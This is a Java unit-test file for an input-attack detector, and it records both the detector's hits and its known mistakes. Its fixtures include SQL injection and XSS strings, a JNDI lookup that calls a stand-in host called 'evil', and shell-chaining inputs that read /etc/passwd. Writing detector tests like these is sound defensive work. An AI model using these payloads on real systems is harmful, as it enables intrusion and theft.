package com.honeyswitch.proxy;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.CsvSource;
import org.junit.jupiter.params.provider.ValueSource;
import org.junit.jupiter.api.Test;

/**
 * Pins the detector's current behaviour, known mistakes included, so the
 * detector rework can show exactly what it changes. See eval/README.md.
 */
class DetectorTest {

  @ParameterizedTest
  @ValueSource(
      strings = {
        "1' OR '1'='1",
        "admin'--",
        "1; DROP TABLE users",
        "UNION SELECT password FROM users",
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "javascript:alert(document.cookie)",
        "${jndi:ldap://evil/a}",
        "Runtime.getRuntime().exec('id')",
      })
  void flagsCommonAttacks(String input) {
    assertTrue(Detector.isMalicious(input));
  }

  @ParameterizedTest
  @ValueSource(strings = {"alice", "alice@example.com", "2026-12-11", "blue running shoes", ""})
  void passesPlainInput(String input) {
    assertFalse(Detector.isMalicious(input));
  }

  @Test
  void nullIsClean() {
    assertFalse(Detector.isMalicious(null));
  }

  // Current mistakes, measured in eval/: any apostrophe or semicolon is treated
  // as SQL injection, and shell command chaining is not recognised.
  @ParameterizedTest
  @ValueSource(strings = {"O'Brien", "Can't log in", "Flat 4; ring twice"})
  void currentlyFlagsNormalPunctuation(String input) {
    assertTrue(Detector.isMalicious(input));
  }

  @ParameterizedTest
  @ValueSource(strings = {"| cat /etc/passwd", "&& whoami", " or 2 > 1"})
  void currentlyMissesSomeAttacks(String input) {
    assertFalse(Detector.isMalicious(input));
  }

  @ParameterizedTest
  @CsvSource(
      delimiter = '|',
      value = {
        "1' OR '1'='1 | SQL Injection",
        "<script>x</script> | XSS",
        "${7*7} | RCE",
        "hello | Unknown",
      })
  void labelsAttackType(String input, String expected) {
    assertEquals(expected, Detector.attackType(input));
  }
}
